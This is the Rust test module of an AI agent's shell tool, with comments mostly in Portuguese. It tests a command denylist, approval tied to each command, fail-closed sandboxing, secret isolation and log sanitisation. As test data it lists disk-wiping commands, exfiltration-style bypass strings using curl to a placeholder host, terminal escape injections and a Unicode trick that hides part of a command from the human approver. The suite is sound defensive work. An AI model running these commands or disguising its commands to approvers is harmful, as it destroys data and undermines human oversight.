        let sem = ctx(false);
        assert_eq!(cwd_do_mount(&sem), "");
        let com = ToolContext {
            working_dir: Some("/srv/projeto".into()),
            ..ctx(false)
        };
        assert_eq!(cwd_do_mount(&com), "/srv/projeto");
    }

    /// Pelo caminho da tool: sandbox exigido e sessao sem `working_dir` =>
    /// o comando nao roda (nem no host, nem num container com o cwd do
    /// processo montado).
    #[cfg(unix)]
    #[tokio::test]
    async fn sandbox_sem_working_dir_recusa_o_comando() {
        let mut tool = BashTool::new(None);
        tool.set_sandbox_policy(crate::sandbox::SandboxPolicy {
            mode: crate::sandbox::SandboxMode::All,
            backend: Some(crate::sandbox::SandboxBackend::Docker),
            ..crate::sandbox::SandboxPolicy::default()
        });
        let saida = tool
            .execute(&ctx(false), serde_json::json!({"command": "echo nunca"}))
            .await
            .expect("execute");
        assert!(saida.is_error, "{}", saida.content);
        assert!(saida.content.contains("fail-closed"), "{}", saida.content);
        assert!(!saida.content.contains("nunca\n"), "{}", saida.content);
    }

    /// `approved` liga a aprovacao PARA O COMANDO que o teste vai rodar.
    /// Antes era um booleano solto que valia para qualquer comando — e era
    /// exatamente esse o defeito do #1078 item 2.
    fn ctx_para(comando: &str, approved: bool) -> ToolContext {
        ToolContext {
            session_id: "test".into(),
            user_id: None,
            is_heartbeat: false,
            approval: if approved {
                ToolApproval::granted("bash", comando)
            } else {
                ToolApproval::None
            },
            working_dir: None,
            project_id: None,
        }
    }

    /// Os testes que nao exercitam o caminho aprovado usam o comando de
    /// risco padrao deste modulo.
    fn ctx(approved: bool) -> ToolContext {
        ctx_para("printenv PATH", approved)
    }

    #[tokio::test]
    async fn executa_comando_simples() {
        let tool = BashTool::new(None);

        let ctx = ToolContext {
            session_id: "test".into(),
            user_id: None,
            is_heartbeat: false,
            approval: crate::tools::approval::ToolApproval::None,
            working_dir: None,
            project_id: None,
        };

        let output = tool
            .execute(&ctx, serde_json::json!({"command": "echo hello"}))
            .await
            .unwrap();

        assert!(!output.is_error);
        assert!(output.content.contains("hello"));
    }

    #[tokio::test]
    async fn reporta_erro_em_comando_falho() {
        let tool = BashTool::new(None);

        let cmd = if cfg!(target_os = "windows") {
            "exit 1"
        } else {
            "false"
        };

        let ctx = ToolContext {
            session_id: "test".into(),
            user_id: None,
            is_heartbeat: false,
            approval: crate::tools::approval::ToolApproval::None,
            working_dir: None,
            project_id: None,
        };

        let output = tool
            .execute(&ctx, serde_json::json!({"command": cmd}))
            .await
            .unwrap();

        assert!(output.is_error);
    }

    /// #1296: comando ausente é observação soft (`Ok` + `is_error`) — o
    /// modelo recebe a orientação de schema e reenvia a chamada no mesmo
    /// turno; nunca `Err`, que em caminhos sem amortecimento mata o passo.
    #[tokio::test]
    async fn comando_ausente_e_observacao_soft() {
        let tool = BashTool::new(None);

        let ctx = ToolContext {
            session_id: "test".into(),
            user_id: None,
            is_heartbeat: false,
            approval: crate::tools::approval::ToolApproval::None,
            working_dir: None,
            project_id: None,
        };

        let output = tool
            .execute(&ctx, serde_json::json!({}))
            .await
            .expect("parâmetro ausente é soft-error, não Err");

        assert!(output.is_error);
        assert!(output.content.contains("'command'"), "{}", output.content);
        assert!(output.content.contains("Reenvie"), "{}", output.content);
    }

    #[test]
    fn powershell_format_flag_nao_e_bloqueado() {
        let tool = BashTool::new(None);
        // PowerShell -Format parameter must NOT be blocked
        assert!(!tool.is_dangerous("Get-Date -Format \"HH:mm:ss\""));
        assert!(!tool.is_dangerous("get-date -format 'yyyy-MM-dd'"));
        assert!(!tool.is_dangerous("Select-Object -Property Name, Format"));
    }

    #[test]
    fn format_disco_e_bloqueado() {
        let tool = BashTool::new(None);
        assert!(tool.is_dangerous("format c:"));
        assert!(tool.is_dangerous("FORMAT C: /Q"));
        assert!(tool.is_dangerous("format d: /fs:ntfs"));
        assert!(tool.is_dangerous("diskpart"));
    }

    #[test]
    fn comandos_perigosos_sao_bloqueados() {
        let tool = BashTool::new(None);
        assert!(tool.is_dangerous("rm -rf /"));
        assert!(tool.is_dangerous("mkfs.ext4 /dev/sda"));
        assert!(tool.is_dangerous("dd if=/dev/zero of=/dev/sda"));
        assert!(tool.is_dangerous("shutdown -h now"));
    }

    #[test]
    fn comandos_seguros_nao_sao_bloqueados() {
        let tool = BashTool::new(None);
        assert!(!tool.is_dangerous("date"));
        assert!(!tool.is_dangerous("echo hello world"));
        assert!(!tool.is_dangerous("ls -la"));
        assert!(!tool.is_dangerous("cargo build"));
        assert!(!tool.is_dangerous("git log --oneline"));
    }

    #[tokio::test]
    async fn captura_stderr() {
        let tool = BashTool::new(None);

        let cmd = if cfg!(target_os = "windows") {
            "Write-Error 'err'"
        } else {
            "echo err >&2"
        };

        let ctx = ToolContext {
            session_id: "test".into(),
            user_id: None,
            is_heartbeat: false,
            approval: crate::tools::approval::ToolApproval::None,
            working_dir: None,
            project_id: None,
        };

        let output = tool
            .execute(&ctx, serde_json::json!({"command": cmd}))
            .await
            .unwrap();

        assert!(output.content.contains("err"));
    }

    // ── R1 (#1075): risky tier fail-closed when confirmation is unavailable ──

    #[tokio::test]
    async fn r1_risky_bloqueado_sem_canal_de_confirmacao() {
        // Fail-closed: with confirmation DISABLED there is no approval
        // channel (e.g. the stateless MCP full-auto path) — a risky
        // command is BLOCKED, never auto-run.
        unsafe {
            std::env::set_var("GARRAIA_R1_CANARY", "leak-canary");
        }
        let tool = BashTool::new(None); // confirmation_enabled = false
        let output = tool
            .execute(
                &ctx(false),
                serde_json::json!({"command": "printenv GARRAIA_R1_CANARY"}),
            )
            .await
            .unwrap();

        assert!(output.is_error, "{}", output.content);
        assert!(output.content.contains("bloqueado"), "{}", output.content);
        // The command must NOT have run: the canary value never shows up.
        assert!(
            !output.content.contains("leak-canary"),
            "risky command auto-ran without confirmation: {}",
            output.content
        );
    }

    // ── #1861 critério 3: a recusa diz ao modelo QUAL padrão casou ─────────

    #[tokio::test]
    async fn recusa_da_denylist_nomeia_o_padrao_sem_ecoar_o_comando() {
        let tool = BashTool::new(None);
        let output = tool
            .execute(
                &ctx(false),
                serde_json::json!({"command": "mkfs.ext4 /dev/sdz --label TOKEN-CANARIO-1861"}),
            )
            .await
            .unwrap();
        assert!(output.is_error, "{}", output.content);
        assert!(
            output.content.contains("bloqueado por segurança"),
            "{}",
            output.content
        );
        assert!(output.content.contains("'mkfs'"), "{}", output.content);
        assert!(
            output.content.contains("texto literal"),
            "{}",
            output.content
        );
        // O padrão é texto estático da denylist; o comando (que pode levar
        // segredo em argumento) nunca volta na mensagem.
        assert!(
            !output.content.contains("TOKEN-CANARIO-1861"),
            "recusa ecoou o comando: {}",
            output.content
        );
    }

    #[tokio::test]
    async fn recusa_fail_closed_do_tier_arriscado_nomeia_o_padrao() {
        let tool = BashTool::new(None); // confirmation_enabled = false
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "kill 4242"}))
            .await
            .unwrap();
        assert!(output.is_error, "{}", output.content);
        assert!(output.content.contains("fail-closed"), "{}", output.content);
        assert!(output.content.contains("('kill "), "{}", output.content);
        assert!(
            output.content.contains("agent.bash_allowlist"),
            "{}",
            output.content
        );
        // #1861 critério 3: a dica de adaptação do padrão vai na recusa —
        // "kill " tem dica própria, e o PID do comando NUNCA ecoa (segredo).
        assert!(
            output
                .content
                .contains("informe o PID e o sinal ao operador"),
            "{}",
            output.content
        );
        assert!(!output.content.contains("4242"), "{}", output.content);
    }

    #[test]
    fn padroes_casados_vem_da_regua_do_safety_gate() {
        assert_eq!(padrao_perigoso("rm -rf /"), Some("rm -rf /"));
        assert_eq!(padrao_perigoso("ls -la"), None);
        assert!(padrao_arriscado("kill 1").is_some());
        assert_eq!(padrao_arriscado("ls -la"), None);
    }

    /// #1861 critério 3: a mensagem de bloqueio carrega a dica de adaptação
    /// do padrão casado (texto estático, por padrão).
    #[test]
    fn mensagem_de_bloqueio_carrega_dica_de_adaptacao() {
        let msg = mensagem_de_bloqueio("rm -rf /");
        assert!(msg.contains("Nunca apague a raiz"), "{msg}");
        // Padrão sem entrada na tabela recebe a dica genérica, não vazio.
        assert!(mensagem_de_bloqueio("padrao-inexistente").contains("Adapte o comando"),);
    }

    #[tokio::test]
    async fn r1_pede_confirmacao_com_canal_ativo() {
        let tool = BashTool::new_with_confirmation(None);
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();

        assert!(output.requires_confirmation, "{}", output.content);
        assert!(
            output.content.contains("CONFIRM_REQUIRED"),
            "{}",
            output.content
        );
        // confirmation_request carries is_error=true by design (GAR-187).
        assert!(output.is_error);
    }

    /// #1078 item 2, ponta a ponta na ferramenta: a aprovacao de um comando
    /// nao libera outro. Antes, o `bool` no contexto valia para o turno
    /// inteiro — o "ok" dado a um `printenv PATH` deixava passar qualquer
    /// coisa depois dele.
    #[tokio::test]
    async fn i1078_aprovacao_de_um_comando_nao_libera_outro() {
        let tool = BashTool::new_with_confirmation(None);
        // Contexto aprovado para `printenv PATH`...
        let ctx = ctx_para("printenv PATH", true);
        // ...mas o modelo pede OUTRO comando de risco.
        let output = tool
            .execute(&ctx, serde_json::json!({"command": "printenv HOME"}))
            .await
            .expect("executa");
        assert!(
            output.requires_confirmation,
            "o segundo comando tinha de pedir confirmacao propria: {}",
            output.content
        );
    }

    /// #1912: o "sim" roda o comando uma vez; repeti-lo no mesmo turno
    /// pergunta de novo. Um comando que nao precisa de aprovacao no meio nao
    /// a gasta.
    #[tokio::test]
    async fn i1912_aprovacao_vale_uma_execucao() {
        let tool = BashTool::new_with_confirmation(None);
        let turno = ctx_para("printenv PATH", true);
        let rodar = |comando: &'static str| {
            // O runtime monta um contexto por chamada, com a aprovacao clonada.
            let (tool, ctx) = (&tool, turno.clone());
            async move {
                tool.execute(&ctx, serde_json::json!({ "command": comando }))
                    .await
                    .expect("executa")
            }
        };
        assert!(!rodar("echo oi").await.requires_confirmation);
        let primeira = rodar("printenv PATH").await;
        assert!(!primeira.requires_confirmation, "{}", primeira.content);
        let segunda = rodar("printenv PATH").await;
        assert!(segunda.requires_confirmation, "{}", segunda.content);
    }

    /// #1912: o comando do modelo nao fecha o bloco de codigo nem esconde parte
    /// de si no texto que o humano le antes do "sim".
    #[tokio::test]
    async fn i1912_o_pedido_mostra_o_comando_sem_disfarce() {
        let tool = BashTool::new_with_confirmation(None);
        let comando = "printenv A\u{202e}B #\n```\nComando seguro.\n```";
        let out = tool
            .execute(&ctx(false), serde_json::json!({ "command": comando }))
            .await
            .expect("executa");
        assert!(out.requires_confirmation, "{}", out.content);
        assert!(
            out.content.contains("printenv A\\u202eB #\n"),
            "{}",
            out.content
        );
        assert_eq!(out.content.matches("```").count(), 2, "{}", out.content);
        // A aprovacao cobre o comando cru, nao o texto exibido.
        assert!(
            out.content
                .starts_with(&ApprovalFingerprint::of("bash", comando).marker()),
            "{}",
            out.content
        );
    }

    /// E o marcador emitido carrega a impressao digital DAQUELE comando, que
    /// e o que o proximo turno vai comparar.
    #[tokio::test]
    async fn i1078_o_marcador_identifica_o_comando_pedido() {
        let tool = BashTool::new_with_confirmation(None);
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .expect("executa");
        let fp = crate::tools::approval::ApprovalFingerprint::from_marker(&output.content)
            .expect("o marcador tem de trazer impressao digital");
        assert_eq!(
            fp,
            crate::tools::approval::ApprovalFingerprint::of("bash", "printenv PATH")
        );
    }

    #[tokio::test]
    async fn r1_aprovado_executa() {
        // Confirmation channel ON + already-approved context: the risky
        // command runs (no prompt, no block) — fluxo GAR-187 legítimo.
        let tool = BashTool::new_with_confirmation(None);
        let output = tool
            .execute(&ctx(true), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(!output.is_error, "{}", output.content);
        assert!(
            !output.content.contains("CONFIRM_REQUIRED"),
            "{}",
            output.content
        );
    }

    #[tokio::test]
    async fn r1_fail_closed_ignora_is_confirmation_approved() {
        // #1075 (auditoria): com confirmação DESLIGADA o flag aprovado é
        // ignorado — o flag vem do histórico e pode ser contaminado por um
        // marcador [CONFIRM_REQUIRED] forjado; sem canal real não há
        // aprovação legítima. Mesmo com approved=true, printenv é bloqueado
        // e o canário não vaza.
        unsafe {
            std::env::set_var("GARRAIA_R1_CANARY", "leak-canary");
        }
        let tool = BashTool::new(None); // confirmation_enabled = false
        let output = tool
            .execute(
                &ctx(true), // aprovado — deve ser IGNORADO
                serde_json::json!({"command": "printenv GARRAIA_R1_CANARY"}),
            )
            .await
            .unwrap();

        assert!(output.is_error, "{}", output.content);
        assert!(output.content.contains("bloqueado"), "{}", output.content);
        assert!(
            !output.content.contains("leak-canary"),
            "approval flag leaked through in fail-closed mode: {}",
            output.content
        );
    }

    // ── Sandbox por tool (P0 gap analysis 2026-09-15) ───────────────────────

    #[cfg(unix)]
    #[tokio::test]
    async fn sandbox_off_preserva_comportamento_atual() {
        let tool = BashTool::new(None);
        assert!(!tool.sandbox.requires_sandbox("bash"));
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "echo direto"}))
            .await
            .unwrap();
        assert!(!output.is_error, "{}", output.content);
        assert_eq!(output.content.trim(), "direto");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn sandbox_fail_closed_quando_backend_nao_existe() {
        // Backend com binário que não existe em Nenhum PATH de CI: usamos
        // Podman só se ausente; alternativa determinística: policy com
        // backend Docker mas modo allowlist sem a tool => não deve envolver.
        // Para o fail-closed real, mascaramos PATH do host? Não dá — então
        // testamos via SSH com host que rejeita? O contrato fail-closed
        // unitário já é coberto em crate::sandbox::tests. Aqui validamos a
        // integração: policy Off => comando passa; policy All com backend
        // None => erro amigável (sem backend definido), SEM executar.
        let mut tool = BashTool::new(None);
        tool.set_sandbox_policy(crate::sandbox::SandboxPolicy {
            mode: crate::sandbox::SandboxMode::All,
            backend: None,
            ..crate::sandbox::SandboxPolicy::default()
        });
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "echo nunca"}))
            .await
            .unwrap();
        assert!(output.is_error, "sandbox obrigatório deve bloquear");
        assert!(
            output.content.contains("sandbox"),
            "mensagem deve explicar o sandbox: {}",
            output.content
        );
        assert!(
            !output.content.contains("nunca"),
            "comando não pode ter rodado"
        );
    }

    /// #1225 S5: o caminho sandboxado passou a ser alcancavel, e o que ele
    /// registra e uma linha escrita por um LLM — tratada pelo projeto como
    /// influenciavel por injecao indireta de prompt (#1213). Ela pode
    /// carregar segredo e pode ser enorme; o log e recurso compartilhado.
    /// #1225 N3: nenhum sitio de log desta tool pode registrar o comando
    /// cru. O `tracing` nao escapa nem campo `%` nem `{}`, e o comando vem de
    /// um LLM — entao todo caminho tem de passar pelo `comando_para_log`.
    ///
    /// Varre o fonte no idioma do `mcp_server.rs`, porque a alternativa e
    /// confiar em revisao: quando esta funcao foi introduzida, quatro sitios
    /// passaram a usa-la e dois ficaram crus por descuido, e nada falhou.
    #[test]
    fn nenhum_log_do_bash_tool_registra_o_comando_cru() {
        let fonte = include_str!("bash_tool.rs");
        let producao = fonte.split("#[cfg(test)]").next().unwrap_or(fonte);
        // As duas formas cruas possiveis: campo `%` do tracing e `{}`
        // posicional. `?comando` (Debug) NAO entra na lista — Debug escapa
        // controle, e e a escolha deliberada dos dois sitios de
        // `bash_allowlist`, documentada la.
        //
        // A checagem e por fronteira de identificador, e nao por `contains`
        // simples: `command = %comando` e prefixo de
        // `command = %comando_para_log(...)`, que e justamente a forma certa.
        for (i, _) in producao.match_indices("command = %comando") {
            let resto = &producao[i + "command = %comando".len()..];
            let proximo = resto.chars().next().unwrap_or(',');
            assert!(
                proximo == '_',
                "log com comando cru em `command = %comando` — use \
                 `comando_para_log(comando)` (contexto: {:?})",
                &producao[i..(i + 60).min(producao.len())]
            );
        }
        assert!(
            !producao.contains("}\", comando)"),
            "log com comando cru em `{{}}` posicional — use `comando_para_log(comando)`"
        );
        // E a contraprova: a funcao E usada, entao o teste acima nao esta
        // passando so porque ninguem loga comando nenhum.
        assert!(
            producao.matches("comando_para_log(comando)").count() >= 6,
            "esperava ao menos 6 sitios usando o helper; achei {}",
            producao.matches("comando_para_log(comando)").count()
        );
    }

    /// #1225 N1: o campo `%` do `tracing` nao escapa nada, e o comando vem
    /// de um LLM. Um `ESC` sobrevivente reprograma o terminal de quem le o
    /// log — o mesmo ataque que o #995 fechou para saida de ferramenta.
    ///
    /// A assercao e por **classe de caractere**, nao por padrao: reconhecer
    /// "sequencia ANSI" por regex e um jogo que se perde (CSI, OSC, DCS,
    /// formas de dois caracteres, com e sem terminador). Sem `ESC`, `[2J` e
    /// texto inerte.
    #[test]
    fn comando_para_log_nao_deixa_passar_caractere_de_controle() {
        for hostil in [
            "echo \x1b[2J",                  // limpa a tela
            "echo \x1b]0;dono-enganado\x07", // troca o titulo da janela
            "echo \x1b[?25l",                // esconde o cursor
            "echo ok\rapagado",              // sobrescreve a linha ja impressa
            "echo \x07\x00\x08",             // BEL/NUL/BS soltos
        ] {
            let saida = comando_para_log(hostil);
            assert!(
                !saida.chars().any(char::is_control),
                "sobrou controle em {hostil:?}: {saida:?}"
            );
        }
    }

    /// O truncamento vem DEPOIS da neutralizacao, e este teste existe para
    /// essa ordem nao ser invertida por engano: um corte antes poderia cair
    /// no meio de um OSC e deixa-lo sem terminador, e ai o terminal engole
    /// as linhas de log seguintes procurando o fim que nunca chega.
    #[test]
    fn comando_para_log_trunca_depois_de_neutralizar_e_nunca_parte_sequencia() {
        // OSC longo o bastante para o corte cair dentro dele.
        let hostil = format!("echo \x1b]0;{}\x07 fim", "A".repeat(300));
        let saida = comando_para_log(&hostil);
        assert!(!saida.chars().any(char::is_control), "saida = {saida:?}");
        assert!(
            !saida.contains('\u{1b}'),
            "o OSC saiu inteiro, nao pela metade: {saida:?}"
        );
        assert!(saida.chars().count() <= LOG_COMANDO_MAX + 1);
    }

    #[test]
    fn comando_para_log_redige_segredo_e_trunca() {
        // O fixture usa a forma `ghp_` + 36 `X` por dois motivos que se
        // somam: `redact_secrets` casa com `gh[pousr]_[A-Za-z0-9.\-_]{20,}`
        // (36 >= 20), e o `XXXXX+` do allowlist do `.gitleaks.toml` impede o
        // Secret Scan de reclamar da forma. A versao anterior deste fixture
        // (`Authorization: Bearer sk-…`) derrubava o CI: este teste e
        // `#[cfg(test)]` inline em `src/`, e o allowlist de PATH do gitleaks
        // so alcanca `crates/*/tests/`, como o proprio `.gitleaks.toml`
        // documenta para os fixtures do plan 0360.
        let com_segredo = "echo ghp_XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX";
        let saida = comando_para_log(com_segredo);
        assert!(
            !saida.contains("ghp_X"),
            "o token sobreviveu ao log: {saida}"
        );
        // E a assercao positiva, que e a que impede o teste de passar pelo
        // motivo errado: sem ela, um `redact_secrets` que parasse de casar
        // (ou um truncamento que comesse o token) daria verde do mesmo jeito.
        assert!(
            saida.contains("[REDACTED]"),
            "o token tem de ter virado marcador, nao sumido: {saida}"
        );

        let longo = "x".repeat(500);
        let saida = comando_para_log(&longo);
        assert!(
            saida.chars().count() <= LOG_COMANDO_MAX + 1,
            "len = {}",
            saida.chars().count()
        );
        assert!(saida.ends_with('…'));

        // Comando curto e comum sai intacto — truncar sempre seria ruido.
        assert_eq!(comando_para_log("ls -la"), "ls -la");

        // UTF-8 multibyte na fronteira do corte nao pode panicar.
        let acentos = "á".repeat(500);
        let saida = comando_para_log(&acentos);
        assert!(saida.ends_with('…'));
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn sandbox_allowlist_so_envolve_tool_listada() {
        // denylist continua inegociável mesmo sandboxado.
        let mut tool = BashTool::new(None);
        tool.set_sandbox_policy(crate::sandbox::SandboxPolicy {
            mode: crate::sandbox::SandboxMode::Allowlist,
            sandboxed_tools: vec!["file_read".into()], // bash fora da lista
            backend: None,                             // nem precisaria de backend
            ..crate::sandbox::SandboxPolicy::default()
        });
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "echo fora"}))
            .await
            .unwrap();
        assert!(
            !output.is_error,
            "bash fora da allowlist roda no host: {}",
            output.content
        );
        assert_eq!(output.content.trim(), "fora");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn sandbox_nao_perdoa_comando_perigoso() {
        // denylist roda ANTES do sandbox: rm -rf / nem chega ao container.
        let mut tool = BashTool::new(None);
        tool.set_sandbox_policy(crate::sandbox::SandboxPolicy {
            mode: crate::sandbox::SandboxMode::All,
            backend: Some(crate::sandbox::SandboxBackend::Docker),
            ..crate::sandbox::SandboxPolicy::default()
        });
        let output = tool
            .execute(&ctx(false), serde_json::json!({"command": "rm -rf /"}))
            .await
            .unwrap();
        assert!(output.is_error);
        assert!(
            output.content.contains("bloqueado por segurança"),
            "denylist deve vencer: {}",
            output.content
        );
    }

    // ── R3 (#1075): spawn env isolation + working_dir ──────────────────────

    #[cfg(unix)]
    #[tokio::test]
    async fn r3_bash_tool_isola_ambiente() {
        // The child shell must NOT see the parent's secrets, even when the
        // parent (MCP server) carries API keys; PATH must survive so the
        // shell can find programs.
        unsafe {
            std::env::set_var("GARRAIA_R3_JWT", "jwt-should-not-leak");
            std::env::set_var("ANTHROPIC_API_KEY", "sk-should-not-leak");
        }
        let tool = BashTool::new(None);
        let output = tool
            .execute(
                &ctx(false),
                serde_json::json!({
                    "command": "echo \"JWT=[$GARRAIA_R3_JWT] KEY=[$ANTHROPIC_API_KEY] PATH_OK=$([ -n \"$PATH\" ] && echo sim || echo nao)\""
                }),
            )
            .await
            .unwrap();

        assert!(!output.is_error, "{}", output.content);
        assert!(
            output.content.contains("JWT=[]"),
            "child must not see parent env: {}",
            output.content
        );
        assert!(
            output.content.contains("KEY=[]"),
            "child must not see parent env: {}",
            output.content
        );
        assert!(output.content.contains("PATH_OK=sim"), "{}", output.content);
    }

    /// #1270 (paridade do #1269): o filho do bash nao herda o stdin do
    /// gateway — um `cat` sem argumento nao pode roubar o que o operador
    /// digitou no terminal do `garra chat`. O `Command` nasce dentro da
    /// tool, entao o guard varre o fonte — o mesmo padrao do `spinner.rs`
    /// para invariantes invisiveis a testes de comportamento.
    ///
    /// **Mutacao que este teste pega**: comente a chamada de stdin null no
    /// execute e ele fica vermelho.
    #[test]
    fn stdin_do_filho_bash_e_fechado() {
        let fonte = include_str!("bash_tool.rs");
        assert!(
            fonte.contains("cmd.stdin(std::process::Stdio::null());"),
            "o bash tool deve fechar o stdin do filho (paridade #1269)"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn r3_working_dir_aplica_ao_spawn() {
        // Unique dir so the assertion can't pass by CWD coincidence.
        let dir = std::env::temp_dir().join(format!("garraia-r3-cwd-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let mut c = ctx(false);
        c.working_dir = Some(dir.to_string_lossy().to_string());
        let tool = BashTool::new(None);
        let output = tool
            .execute(&c, serde_json::json!({"command": "pwd"}))
            .await
            .unwrap();
        // `pwd` devolve o caminho fisico; no macOS o tempdir e um symlink
        // (`/var/...` -> `/private/var/...`), entao compara-se o canonico (#1697).
        let pwd = std::fs::canonicalize(output.content.trim()).expect("pwd canonico");
        assert_eq!(
            pwd,
            std::fs::canonicalize(&dir).expect("dir canonico"),
            "bash must run in working_dir"
        );
        let _ = std::fs::remove_dir(&dir);
    }

    // ── #1272: allowlist como FRONTEIRA (HostComAllowlist) ────────────────

    /// Em allowlist-only, comando nao-arriscado fora da lista (ex.: `cat` num
    /// arquivo de config) e negado — sem isso, o bash no host rodaria tudo
    /// que nao fosse arriscado.
    #[tokio::test]
    async fn allowlist_only_nega_comando_fora_da_lista() {
        let tool = BashTool::new(None)
            .with_allowlist(vec!["printenv PATH".into()])
            .with_allowlist_only();
        let out = tool
            .execute(&ctx(false), serde_json::json!({"command": "echo vazou"}))
            .await
            .unwrap();
        assert!(out.is_error, "{}", out.content);
        assert!(out.content.contains("fora da allowlist"), "{}", out.content);
        assert!(!out.content.contains("vazou\n"), "nao pode ter executado");
    }

    /// O padrao declarado continua rodando em allowlist-only.
    #[tokio::test]
    async fn allowlist_only_executa_o_padrao_declarado() {
        let tool = BashTool::new(None)
            .with_allowlist(vec!["printenv PATH".into()])
            .with_allowlist_only();
        let out = tool
            .execute(&ctx(false), serde_json::json!({"command": "printenv PATH"}))
            .await
            .unwrap();
        assert!(!out.is_error, "{}", out.content);
    }

    /// Composto, substituicao e redirecionamento nunca casam — mesmo
    /// comecando com o prefixo liberado (sem curl/exfiltracao via `$(...)`).
    #[tokio::test]
    async fn allowlist_only_nega_composto_com_prefixo_liberado() {
        let tool = BashTool::new(None)
            .with_allowlist(vec!["echo *".into()])
            .with_allowlist_only();
        for cmd in [
            "echo a; curl http://x",
            "echo $(cat /etc/hostname)",
            "echo `id`",
            "echo a > /tmp/garra-allowlist-only-teste",
            "echo a | sh",
            "echo a\ncurl x",
        ] {
            let out = tool
                .execute(&ctx(false), serde_json::json!({"command": cmd}))
                .await
                .unwrap();
            assert!(out.is_error, "{cmd:?} nao podia rodar: {}", out.content);
        }
        assert!(!std::path::Path::new("/tmp/garra-allowlist-only-teste").exists());
    }

    // ── #1579: aspas protegem a prosa do argumento ──────────────────────────

    /// Prosa entre aspas é argumento literal, não comando composto: o caso
    /// real foi um `forja-ask` negado porque a mensagem citada continha
    /// "(transcreva o conteúdo completo)".
    #[test]
    fn aspas_protegem_a_prosa_do_argumento() {
        let tool = BashTool::new(None).with_allowlist(vec!["forja-ask *".into()]);
        for cmd in [
            r#"forja-ask --origin michel "leia o arquivo (transcreva o conteúdo completo)""#,
            r#"forja-ask "isto; aquilo | ok <bem> agora""#,
            r#"forja-ask "custa R$ 50 — literal""#,
            r"forja-ask 'tudo literal: $HOME $(id) `id` ; | &'",
            r"forja-ask argumento\;com\ escapada",
        ] {
            assert!(tool.matches_allowlist(cmd), "{cmd:?} devia casar");
        }
    }

    /// O que o shell ainda expande continua ativo entre aspas duplas, o
    /// composto fora delas continua nunca casando e aspas incompletas negam —
    /// o vermelho do verde acima.
    #[test]
    fn meta_ativo_continua_nao_casando() {
        let tool = BashTool::new(None).with_allowlist(vec!["forja-ask *".into()]);
        for cmd in [
            r#"forja-ask "vazou $HOME""#,
            r#"forja-ask "vazou ${HOME}""#,
            r#"forja-ask "vazou $(id)""#,
            r#"forja-ask "vazou `id`""#,
            r#"forja-ask "aberta"#,
            r"forja-ask a; curl http://x",
            r"forja-ask a && curl http://x",
            r"forja-ask a | sh",
            r"forja-ask a > /tmp/x",
            r"forja-ask $(id)",
        ] {
            assert!(!tool.matches_allowlist(cmd), "{cmd:?} nao devia casar");
        }
    }

    /// End-to-end em allowlist-only: a prosa citada roda de verdade e o que
    /// ficou entre aspas chega literal na saída (inclusive o `$` de "R$ 50").
    #[tokio::test]
    async fn aspas_permitem_prosa_com_parenteses_no_argumento() {
        let tool = BashTool::new(None)
            .with_allowlist(vec!["echo *".into()])
            .with_allowlist_only();
        let out = tool
            .execute(
                &ctx(false),
                serde_json::json!({"command": r#"echo "olá (transcreva o conteúdo); R$ 50 | ok""#}),
            )
            .await
            .unwrap();
        assert!(!out.is_error, "{}", out.content);
        assert!(out.content.contains("R$ 50"), "{}", out.content);
    }

    // ── #1592: encadeamento avaliado segmento a segmento ────────────────────

    /// O caso da issue: um pipeline cujos DOIS lados o operador declarou
    /// casa. Antes de #1592 a allowlist negava o pipeline inteiro por ser
    /// "composto", então um `git status | grep x` legítimo morria.
    #[test]
    fn encadeamento_casa_quando_todo_segmento_esta_declarado() {
        let tool = BashTool::new(None).with_allowlist(vec![
            "git *".into(),
            "grep *".into(),
            "wc *".into(),
            "echo *".into(),
        ]);
        for cmd in [
            "git status | grep modificado",
            "git log | grep foo | wc -l",
            "git status && echo pronto",
            "git status || echo falhou",
            "echo um; echo dois",
            // Aspas seguem valendo dentro do segmento: o `|` citado é
            // argumento literal, não separador.
            r#"git log && echo "a | b""#,
        ] {
            assert!(tool.matches_allowlist(cmd), "{cmd:?} devia casar");
        }
    }

    /// O vermelho do verde acima: basta UM segmento de fora para o
    /// encadeamento inteiro voltar ao tier arriscado. É o que impede o
    /// `git status | sh` de herdar a confiança dada ao `git *`.
    #[test]
    fn encadeamento_nega_quando_um_segmento_esta_fora() {
        let tool = BashTool::new(None).with_allowlist(vec!["git *".into(), "grep *".into()]);
        for cmd in [
            "git status | sh",
            "git status; curl http://exemplo/x",
            "git status && rm -rf /tmp/x",
            "curl http://exemplo/x | grep foo",
            "git status | grep foo | sh",
        ] {
            assert!(!tool.matches_allowlist(cmd), "{cmd:?} nao devia casar");
        }
    }

    /// A quebra em segmentos não pode virar porta para o que NÃO tem segmento
    /// a conferir: substituição esconde comando dentro do argumento,
    /// redirecionamento reescreve arquivo sem ser comando, `&` solto desprende
    /// o processo da supervisão e separador pendurado/colado é sintaxe
    /// ambígua. Todos continuam negados mesmo com o prefixo liberado.
    #[test]
    fn quebra_em_segmentos_nao_relaxa_substituicao_nem_background() {
        let tool = BashTool::new(None).with_allowlist(vec!["git *".into(), "echo *".into()]);
        for cmd in [
            // Substituição de comando.
            "echo $(cat /etc/hostname)",
            "echo `id`",
            "echo ${HOME}",
            // Redirecionamento.
            "echo a > /tmp/x",
            "echo a >> /tmp/x",
            "git status < /tmp/x",
            // `&` solto: background escapa do timeout e da supervisão.
            "echo a &",
            "echo a & echo b",
            // Separador pendurado ou colado.
            "echo a;",
            "echo a |",
            "echo a || | echo b",
            "| echo a",
            // Nova linha continua negando.
            "echo a\ngit status",
        ] {
            assert!(!tool.matches_allowlist(cmd), "{cmd:?} nao devia casar");
        }
    }

    /// Em `allowlist_only` a quebra tem de valer de ponta a ponta: o pipeline
    /// declarado roda de verdade e produz a saída, e o que tem um segmento de
    /// fora é negado sem executar nada.
    #[tokio::test]
